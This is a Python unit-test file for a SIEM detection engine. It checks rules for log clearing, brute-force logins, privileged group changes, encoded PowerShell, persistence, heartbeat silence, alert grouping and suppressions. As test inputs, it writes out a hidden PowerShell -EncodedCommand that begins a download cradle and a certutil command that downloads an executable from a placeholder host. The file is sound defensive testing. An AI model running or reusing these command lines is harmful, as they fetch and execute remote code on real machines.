"""Unit tests for the MITRE ATT&CK v19 detection engine (US-004)."""

from __future__ import annotations

from datetime import datetime, timedelta, timezone

import pytest

from siem.detection import (
    ALERT_QUIET_TIMEOUT,
    AlertConflictError,
    AlertStatus,
    AlertValidationError,
    DetectionEngine,
    DeviceContext,
    DeviceType,
    Rule,
    RuleStatus,
    SuppressionRule,
    builtin_rules,
    evaluate_heartbeat_silence,
    replay_rule,
)
from siem.normaliser import normalize_record
from siem.schema import (
    Action,
    Category,
    DeviceInfo,
    DeviceOS,
    GroupInfo,
    NormalizedEvent,
    ProcessInfo,
    Severity,
    compute_event_id,
)

BASE_TIME = datetime(2026, 12, 8, 10, 0, 0, tzinfo=timezone.utc)
WIN_DEV = DeviceInfo(id="dev-win-01", hostname="srv-win-01", os=DeviceOS.WINDOWS)
LIN_DEV = DeviceInfo(id="dev-lin-01", hostname="srv-lin-01", os=DeviceOS.LINUX)


def _make_event(
    *,
    key: str,
    device: DeviceInfo = WIN_DEV,
    source: str = "Security",
    event_code: str | None = None,
    category: Category = Category.OTHER,
    action: Action = Action.UNKNOWN,
    user: str | None = None,
    target_user: str | None = None,
    group: GroupInfo | None = None,
    process: ProcessInfo | None = None,
    object_name: str | None = None,
    severity: Severity = Severity.LOW,
    event_time: datetime = BASE_TIME,
    ingest_time: datetime | None = None,
    message: str = "test event",
) -> NormalizedEvent:
    return NormalizedEvent(
        event_id=compute_event_id(device.id, source, key, event_time),
        event_time=event_time,
        ingest_time=ingest_time or (event_time + timedelta(seconds=2)),
        device=device,
        source=source,
        event_code=event_code,
        category=category,
        action=action,
        user=user,
        target_user=target_user,
        group=group,
        process=process,
        object_name=object_name,
        severity=severity,
        message=message,
        raw=f'{{"key":"{key}"}}',
    )


def test_builtin_rules_have_expected_attack_v19_mappings() -> None:
    rules = {r.id: r for r in builtin_rules()}
    assert set(rules) == {f"R00{i}" for i in range(1, 9)}
    assert rules["R001"].attack == ["T1685.005"]
    assert rules["R002"].attack == ["T1110.001"]
    assert rules["R003"].attack == ["T1110.001", "T1078"]
    assert rules["R004"].attack == ["T1136.001", "T1136.002"]
    assert rules["R005"].attack == ["T1098.007"]
    assert rules["R006"].attack == ["T1059.001", "T1027.010"]
    assert rules["R007"].attack == ["T1543.003", "T1053.005"]
    assert rules["R008"].attack == ["T1685"]


def test_a01_r001_windows_audit_log_cleared() -> None:
    engine = DetectionEngine()
    ev = normalize_record(
        {
            "Channel": "Security",
            "EventID": 1102,
            "EventRecordID": 5001,
            "TimeCreated": BASE_TIME.isoformat(),
            "UserData": {"LogFileCleared": {"SubjectUserName": "Administrator"}},
        },
        WIN_DEV,
        "windows.eventlog",
        ingest_time=BASE_TIME + timedelta(seconds=1),
    )
    res = engine.process_event(ev)
    assert len(res.alerts) == 1
    assert res.alerts[0].rule_id == "R001"
    assert res.alerts[0].severity == Severity.CRITICAL
    assert res.alerts[0].attack_ids == ["T1685.005"]
    assert res.event.severity == Severity.CRITICAL
    assert "R001" in res.event.rule_ids

    # Non-Security channel with EventID 1102 must NOT trigger R001
    non_sec = _make_event(
        key="non-sec-1102",
        source="System",
        event_code="1102",
        category=Category.AUDIT,
        action=Action.UNKNOWN,
    )
    assert engine.process_event(non_sec).alerts == []


def test_a02_t08_r002_threshold_case_insensitive_and_window() -> None:
    engine = DetectionEngine()
    earlier_events: list[NormalizedEvent] = []

    # 9 failed logins across mixed username casing -> no R002 alert yet
    for i in range(9):
        ev = _make_event(
            key=f"fail-{i}",
            device=LIN_DEV,
            source="sshd",
            category=Category.AUTHENTICATION,
            action=Action.LOGON_FAILED,
            user="Alice" if i % 2 == 0 else "alice",
            event_time=BASE_TIME + timedelta(seconds=i * 20),
        )
        res = engine.process_event(ev)
        assert res.alerts == []
        assert res.event.severity == Severity.LOW
        earlier_events.append(res.event)

    # 10th failed login within 5 min -> triggers R002 High
    ev10 = _make_event(
        key="fail-9",
        device=LIN_DEV,
        source="sshd",
        category=Category.AUTHENTICATION,
        action=Action.LOGON_FAILED,
        user="ALICE",
        event_time=BASE_TIME + timedelta(minutes=4, seconds=30),
    )
    res10 = engine.process_event(ev10)
    assert len(res10.alerts) == 1
    alert = res10.alerts[0]
    assert alert.rule_id == "R002"
    assert alert.severity == Severity.HIGH
    assert alert.attack_ids == ["T1110.001"]
    assert res10.event.severity == Severity.HIGH
    assert "R002" in res10.event.rule_ids

    # Earlier 9 events keep their baseline severity, and all 10 are linked to alert
    assert all(e.severity == Severity.LOW for e in earlier_events)
    assert len(alert.event_ids) == 10
    for e in earlier_events + [ev10]:
        assert e.event_id in alert.event_ids


def test_r002_does_not_trigger_when_spread_past_5_minutes() -> None:
    engine = DetectionEngine()
    for i in range(9):
        ev = _make_event(
            key=f"spread-{i}",
            device=LIN_DEV,
            source="sshd",
            category=Category.AUTHENTICATION,
            action=Action.LOGON_FAILED,
            user="bob",
            event_time=BASE_TIME + timedelta(seconds=i),
        )
        assert engine.process_event(ev).alerts == []

    # 10th event is 5m01s after the first -> window only holds 1 event
    ev10 = _make_event(
        key="spread-9",
        device=LIN_DEV,
        source="sshd",
        category=Category.AUTHENTICATION,
        action=Action.LOGON_FAILED,
        user="bob",
        event_time=BASE_TIME + timedelta(minutes=5, seconds=1),
    )
    assert engine.process_event(ev10).alerts == []


def test_a03_r003_failed_logins_followed_by_success() -> None:
    engine = DetectionEngine()
    for i in range(10):
        ev = _make_event(
            key=f"bf-{i}",
            source="Security",
            event_code="4625",
            category=Category.AUTHENTICATION,
            action=Action.LOGON_FAILED,
            user="jdoe",
            event_time=BASE_TIME + timedelta(seconds=i * 10),
        )
        engine.process_event(ev)

    # Success 4 min later with different casing -> triggers R003 Critical
    ok_ev = _make_event(
        key="bf-ok",
        source="Security",
        event_code="4624",
        category=Category.AUTHENTICATION,
        action=Action.LOGON_SUCCESS,
        user="JDoe",
        event_time=BASE_TIME + timedelta(minutes=4),
    )
    res = engine.process_event(ok_ev)
    assert [a.rule_id for a in res.alerts] == ["R003"]
    assert res.alerts[0].severity == Severity.CRITICAL
    assert res.alerts[0].attack_ids == ["T1110.001", "T1078"]
    assert res.event.severity == Severity.CRITICAL

    # Success > 10 min after R002 fired for another user does NOT trigger R003
    for i in range(10):
        engine.process_event(
            _make_event(
                key=f"late-ok-{i}",
                source="Security",
                event_code="4625",
                category=Category.AUTHENTICATION,
                action=Action.LOGON_FAILED,
                user="carol",
                event_time=BASE_TIME + timedelta(seconds=i),
            )
        )
    late_ok = _make_event(
        key="late-ok-success",
        source="Security",
        event_code="4624",
        category=Category.AUTHENTICATION,
        action=Action.LOGON_SUCCESS,
        user="carol",
        event_time=BASE_TIME + timedelta(minutes=11),
    )
    assert engine.process_event(late_ok).alerts == []


def test_a04_r004_and_r005_account_and_privileged_group_sid_matching() -> None:
    engine = DetectionEngine()

    created = _make_event(
        key="acct-1",
        source="Security",
        event_code="4720",
        category=Category.ACCOUNT,
        action=Action.ACCOUNT_CREATED,
        user="itadmin",
        target_user="NewHire",
    )
    res4 = engine.process_event(created)
    assert [a.rule_id for a in res4.alerts] == ["R004"]
    assert res4.alerts[0].severity == Severity.MEDIUM
    assert res4.alerts[0].attack_ids == ["T1136.001", "T1136.002"]

    # Windows privileged group matched strictly by SID even with localized group name
    for idx, sid in enumerate(["S-1-5-32-544", "S-1-5-21-100-200-300-512", "S-1-5-21-100-200-300-519"]):
        ev_priv = _make_event(
            key=f"win-priv-{idx}",
            source="Security",
            event_code="4732",
            category=Category.ACCOUNT,
            action=Action.GROUP_MEMBER_ADDED,
            user="itadmin",
            target_user="S-1-5-21-100-200-300-1001",
            group=GroupInfo(name="Administrateurs", sid=sid),
        )
        res5 = engine.process_event(ev_priv)
        assert [a.rule_id for a in res5.alerts] == ["R005"]
        assert res5.alerts[0].severity == Severity.HIGH
        assert res5.alerts[0].attack_ids == ["T1098.007"]

    # Non-privileged SID must NOT fire even if group name says "Administrators"
    ev_non_priv = _make_event(
        key="win-non-priv",
        source="Security",
        event_code="4732",
        category=Category.ACCOUNT,
        action=Action.GROUP_MEMBER_ADDED,
        user="itadmin",
        target_user="S-1-5-21-100-200-300-1002",
        group=GroupInfo(name="Administrators", sid="S-1-5-32-545"),
    )
    assert engine.process_event(ev_non_priv).alerts == []

    # Linux privileged groups (sudo, wheel, admin) case-insensitive
    for grp in ("sudo", "Wheel", "ADMIN"):
        ev_lin = _make_event(
            key=f"lin-priv-{grp}",
            device=LIN_DEV,
            source="usermod",
            category=Category.ACCOUNT,
            action=Action.GROUP_MEMBER_ADDED,
            target_user="deploy",
            group=GroupInfo(name=grp),
        )
        res_lin = engine.process_event(ev_lin)
        assert [a.rule_id for a in res_lin.alerts] == ["R005"]
        assert res_lin.alerts[0].severity == Severity.HIGH

    ev_lin_other = _make_event(
        key="lin-docker",
        device=LIN_DEV,
        source="usermod",
        category=Category.ACCOUNT,
        action=Action.GROUP_MEMBER_ADDED,
        target_user="deploy",
        group=GroupInfo(name="docker"),
    )
    assert engine.process_event(ev_lin_other).alerts == []


def test_a05_r006_powershell_encoded_command() -> None:
    engine = DetectionEngine()
    encoded_cmds = [
        "powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIAA=",
        "powershell.exe -NoP -NonI -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIAA=",
        'pwsh /e "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIAA="',
        "powershell.exe -ec SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIAA=",
    ]
    for i, cmd in enumerate(encoded_cmds):
        ev = _make_event(
            key=f"ps-{i}",
            source="Security",
            event_code="4688",
            category=Category.PROCESS,
            action=Action.PROCESS_STARTED,
            user="analyst",
            process=ProcessInfo(command_line=cmd),
        )
        res = engine.process_event(ev)
        assert [a.rule_id for a in res.alerts] == ["R006"]
        assert res.alerts[0].severity == Severity.HIGH
        assert res.alerts[0].attack_ids == ["T1059.001", "T1027.010"]

    benign = _make_event(
        key="ps-benign",
        source="Security",
        event_code="4688",
        category=Category.PROCESS,
        action=Action.PROCESS_STARTED,
        user="analyst",
        process=ProcessInfo(command_line="powershell.exe -Command Get-Date"),
    )
    assert engine.process_event(benign).alerts == []


def test_a06_r007_new_service_or_scheduled_task() -> None:
    engine = DetectionEngine()
    svc = _make_event(
        key="svc-1",
        source="System",
        event_code="7045",
        category=Category.PERSISTENCE,
        action=Action.SERVICE_INSTALLED,
        object_name="UpdaterSvc",
    )
    task = _make_event(
        key="task-1",
        source="Security",
        event_code="4698",
        category=Category.PERSISTENCE,
        action=Action.TASK_CREATED,
        object_name="\\EvilTask",
    )
    r_svc = engine.process_event(svc)
    r_task = engine.process_event(task)
    assert [a.rule_id for a in r_svc.alerts] == ["R007"]
    assert [a.rule_id for a in r_task.alerts] == ["R007"]
    assert r_svc.alerts[0].severity == Severity.MEDIUM
    assert r_task.alerts[0].severity == Severity.MEDIUM
    assert r_svc.alerts[0].alert_id != r_task.alerts[0].alert_id


def test_a07_r008_heartbeat_silence_thresholds_and_crown_jewel() -> None:
    now = BASE_TIME + timedelta(hours=25)
    devices = [
        DeviceContext(
            id="srv-silent",
            hostname="dc-01",
            os=DeviceOS.WINDOWS,
            device_type=DeviceType.SERVER,
            is_crown_jewel=True,
            last_seen=now - timedelta(minutes=6),
        ),
        DeviceContext(
            id="srv-ok",
            hostname="web-01",
            os=DeviceOS.LINUX,
            device_type=DeviceType.SERVER,
            last_seen=now - timedelta(minutes=2),
        ),
        DeviceContext(
            id="laptop-ok",
            hostname="mbp-01",
            os=DeviceOS.MACOS,
            device_type=DeviceType.LAPTOP,
            last_seen=now - timedelta(hours=23),
        ),
        DeviceContext(
            id="phone-silent",
            hostname="pixel-01",
            os=DeviceOS.ANDROID,
            device_type=DeviceType.PHONE,
            last_seen=now - timedelta(hours=24, minutes=1),
        ),
        DeviceContext(
            id="srv-revoked",
            hostname="old-01",
            os=DeviceOS.LINUX,
            device_type=DeviceType.SERVER,
            last_seen=now - timedelta(hours=5),
            status="revoked",
        ),
    ]
    engine = DetectionEngine()
    alerts = evaluate_heartbeat_silence(devices, now=now, engine=engine)
    by_dev = {a.device_id: a for a in alerts}
    assert set(by_dev) == {"srv-silent", "phone-silent"}
    assert by_dev["srv-silent"].rule_id == "R008"
    assert by_dev["srv-silent"].severity == Severity.HIGH  # crown jewel Medium -> High
    assert by_dev["srv-silent"].attack_ids == ["T1685"]
    assert by_dev["phone-silent"].severity == Severity.MEDIUM

    # Repeated silence check 1 min later groups into the same open alerts
    alerts2 = engine.evaluate_heartbeat_silence(devices, now=now + timedelta(minutes=1))
    assert len(alerts2) == 2
    assert all(a.count == 2 for a in alerts2)
    assert len(engine.alerts) == 2


def test_t07_severity_and_crown_jewel_escalation_without_double_bump() -> None:
    engine = DetectionEngine()
    cj_ctx = DeviceContext(
        id=WIN_DEV.id,
        hostname=WIN_DEV.hostname,
        os=WIN_DEV.os,
        device_type=DeviceType.SERVER,
        is_crown_jewel=True,
    )
    engine.register_device(cj_ctx)

    # Low baseline with no rule match stays Low even on crown jewel
    low_ev = _make_event(key="cj-low", severity=Severity.LOW)
    assert engine.process_event(low_ev).event.severity == Severity.LOW

    # Medium baseline (no rule) -> High
    med_baseline = _make_event(key="cj-med-base", severity=Severity.MEDIUM)
    assert engine.process_event(med_baseline).event.severity == Severity.HIGH

    # R004 (Medium) on crown jewel -> High (NOT Critical!)
    r004_ev = _make_event(
        key="cj-r004",
        source="Security",
        event_code="4720",
        category=Category.ACCOUNT,
        action=Action.ACCOUNT_CREATED,
        target_user="svc_acct",
    )
    r004_res = engine.process_event(r004_ev)
    assert r004_res.event.severity == Severity.HIGH
    assert r004_res.alerts[0].severity == Severity.HIGH

    # R006 (High) on crown jewel -> Critical
    r006_ev = _make_event(
        key="cj-r006",
        source="Security",
        event_code="4688",
        category=Category.PROCESS,
        action=Action.PROCESS_STARTED,
        user="admin",
        process=ProcessInfo(command_line="powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIAA="),
    )
    r006_res = engine.process_event(r006_ev)
    assert r006_res.event.severity == Severity.CRITICAL
    assert r006_res.alerts[0].severity == Severity.CRITICAL

    # R001 (Critical) stays Critical
    r001_ev = _make_event(
        key="cj-r001",
        source="Security",
        event_code="1102",
        category=Category.AUDIT,
        action=Action.AUDIT_LOG_CLEARED,
    )
    r001_res = engine.process_event(r001_ev)
    assert r001_res.event.severity == Severity.CRITICAL
    assert r001_res.alerts[0].severity == Severity.CRITICAL


def test_t09_grouping_50_repeats_status_updates_history_and_quiet_timeout() -> None:
    engine = DetectionEngine()
    alert_ids: set[str] = set()
    for i in range(50):
        ev = _make_event(
            key=f"repeat-{i}",
            source="Security",
            event_code="4698",
            category=Category.PERSISTENCE,
            action=Action.TASK_CREATED,
            object_name="DailyBackup",
            event_time=BASE_TIME + timedelta(seconds=i * 30),
        )
        res = engine.process_event(ev)
        alert_ids.update(a.alert_id for a in res.alerts)

    assert len(alert_ids) == 1
    alert = engine.get_alert(next(iter(alert_ids)))
    assert alert is not None
    assert alert.count == 50
    assert len(alert.event_ids) == 50

    # Acknowledge keeps grouping
    engine.update_alert_status(
        alert.alert_id,
        version=1,
        status=AlertStatus.ACKNOWLEDGED,
        assignee="analyst1",
        actor="analyst1",
        now=BASE_TIME + timedelta(minutes=26),
    )
    ev51 = _make_event(
        key="repeat-50",
        source="Security",
        event_code="4698",
        category=Category.PERSISTENCE,
        action=Action.TASK_CREATED,
        object_name="DailyBackup",
        event_time=BASE_TIME + timedelta(minutes=30),
    )
    res51 = engine.process_event(ev51)
    assert res51.alerts[0].alert_id == alert.alert_id
    assert alert.count == 51

    # Stale version raises conflict; closing without reason raises validation error
    with pytest.raises(AlertConflictError):
        engine.update_alert_status(alert.alert_id, version=1, status=AlertStatus.CLOSED, reason="x")
    with pytest.raises(AlertValidationError):
        engine.update_alert_status(alert.alert_id, version=2, status=AlertStatus.CLOSED, reason="  ")

    # Close with reason -> history kept, and subsequent match opens a new alert
    engine.update_alert_status(
        alert.alert_id,
        version=2,
        status=AlertStatus.CLOSED,
        reason="Verified maintenance",
        actor="analyst1",
        now=BASE_TIME + timedelta(minutes=31),
    )
    assert len(alert.history) == 2
    assert alert.history[0].status == AlertStatus.ACKNOWLEDGED
    assert alert.history[1].status == AlertStatus.CLOSED
    assert alert.history[1].reason == "Verified maintenance"

    ev_after_close = _make_event(
        key="repeat-after-close",
        source="Security",
        event_code="4698",
        category=Category.PERSISTENCE,
        action=Action.TASK_CREATED,
        object_name="DailyBackup",
        event_time=BASE_TIME + timedelta(minutes=35),
    )
    res_new = engine.process_event(ev_after_close)
    assert res_new.alerts[0].alert_id != alert.alert_id
    assert res_new.alerts[0].count == 1

    # Quiet > 1 hour also starts a new alert
    ev_after_quiet = _make_event(
        key="repeat-after-quiet",
        source="Security",
        event_code="4698",
        category=Category.PERSISTENCE,
        action=Action.TASK_CREATED,
        object_name="DailyBackup",
        event_time=BASE_TIME + timedelta(minutes=35) + ALERT_QUIET_TIMEOUT + timedelta(seconds=1),
    )
    res_quiet = engine.process_event(ev_after_quiet)
    assert res_quiet.alerts[0].alert_id != res_new.alerts[0].alert_id


def test_deduplication_and_late_event_handling() -> None:
    engine = DetectionEngine()
    ev = _make_event(
        key="dup-1",
        source="Security",
        event_code="1102",
        category=Category.AUDIT,
        action=Action.AUDIT_LOG_CLEARED,
    )
    first = engine.process_event(ev)
    retry = engine.process_event(ev.model_copy(deep=True))
    assert len(first.alerts) == 1
    assert retry.deduplicated is True
    assert retry.alerts == []
    assert first.alerts[0].count == 1

    # Events > 24h late are flagged "late" and do NOT drive R002/R003
    for i in range(10):
        late_fail = _make_event(
            key=f"late-24h-{i}",
            device=LIN_DEV,
            source="sshd",
            category=Category.AUTHENTICATION,
            action=Action.LOGON_FAILED,
            user="lateuser",
            event_time=BASE_TIME + timedelta(seconds=i),
            ingest_time=BASE_TIME + timedelta(hours=24, minutes=5),
        )
        res = engine.process_event(late_fail)
        assert "late" in res.event.flags
        assert res.alerts == []

    # Events 30 min late (<= 24h, e.g. T-05 reconnect) ARE NOT flagged late and DO drive R002
    for i in range(10):
        buffered_fail = _make_event(
            key=f"buf-30m-{i}",
            device=LIN_DEV,
            source="sshd",
            category=Category.AUTHENTICATION,
            action=Action.LOGON_FAILED,
            user="bufuser",
            event_time=BASE_TIME + timedelta(seconds=i),
            ingest_time=BASE_TIME + timedelta(minutes=30),
        )
        res = engine.process_event(buffered_fail)
        assert "late" not in res.event.flags
        if i == 9:
            assert [a.rule_id for a in res.alerts] == ["R002"]


def test_suppressions_and_dynamic_custom_rules_t16() -> None:
    # Suppression max 30 days validation
    with pytest.raises(ValueError):
        SuppressionRule(
            id="sup-too-long",
            rule_id="R004",
            owner="secops",
            reason="Too long",
            created_at=BASE_TIME,
            expires_at=BASE_TIME + timedelta(days=31),
        )

    active_sup = SuppressionRule(
        id="sup-1",
        rule_id="R004",
        owner="secops",
        reason="CI service account provisioning",
        created_at=BASE_TIME,
        expires_at=BASE_TIME + timedelta(days=7),
        target_user="ci_bot",
    )
    engine = DetectionEngine(suppressions=[active_sup])

    # Suppressed event produces no alert, yet event itself is still returned for storage
    sup_ev = _make_event(
        key="sup-hit",
        source="Security",
        event_code="4720",
        category=Category.ACCOUNT,
        action=Action.ACCOUNT_CREATED,
        target_user="CI_BOT",
        event_time=BASE_TIME + timedelta(days=1),
    )
    sup_res = engine.process_event(sup_ev)
    assert sup_res.alerts == []
    assert sup_res.suppressed_rules == ["R004"]
    assert sup_res.event.event_id == sup_ev.event_id

    # After expiry, suppression no longer applies
    expired_ev = _make_event(
        key="sup-expired",
        source="Security",
        event_code="4720",
        category=Category.ACCOUNT,
        action=Action.ACCOUNT_CREATED,
        target_user="ci_bot",
        event_time=BASE_TIME + timedelta(days=8),
    )
    exp_res = engine.process_event(expired_ev)
    assert [a.rule_id for a in exp_res.alerts] == ["R004"]

    # Custom rule in draft -> ignored in live engine, fires in replay_rule (T-16)
    custom = Rule(
        id="C001",
        title="Certutil download",
        status=RuleStatus.DRAFT,
        severity=Severity.HIGH,
        attack=["T1105"],
        condition='action = process_started AND process.command_line CONTAINS "certutil"',
        group_by=["device", "user"],
    )
    engine.upsert_rule(custom)
    sample = _make_event(
        key="certutil-1",
        source="Security",
        event_code="4688",
        category=Category.PROCESS,
        action=Action.PROCESS_STARTED,
        user="bob",
        process=ProcessInfo(command_line="certutil.exe -urlcache -f http://example.com/a.exe"),
    )
    assert engine.process_event(sample.model_copy(deep=True)).alerts == []

    replay_results = replay_rule(custom, [sample])
    assert len(replay_results) == 1
    assert [a.rule_id for a in replay_results[0].alerts] == ["C001"]
    assert replay_results[0].alerts[0].attack_ids == ["T1105"]

    # Testing status fires alerts with notify=False
    custom_testing = custom.model_copy(update={"id": "C002", "status": RuleStatus.TESTING})
    engine.upsert_rule(custom_testing)
    testing_res = engine.process_event(
        _make_event(
            key="certutil-2",
            source="Security",
            event_code="4688",
            category=Category.PROCESS,
            action=Action.PROCESS_STARTED,
            user="bob",
            process=ProcessInfo(command_line="certutil.exe -decode a b"),
        )
    )
    assert [a.rule_id for a in testing_res.alerts] == ["C002"]
    assert testing_res.alerts[0].notify is False
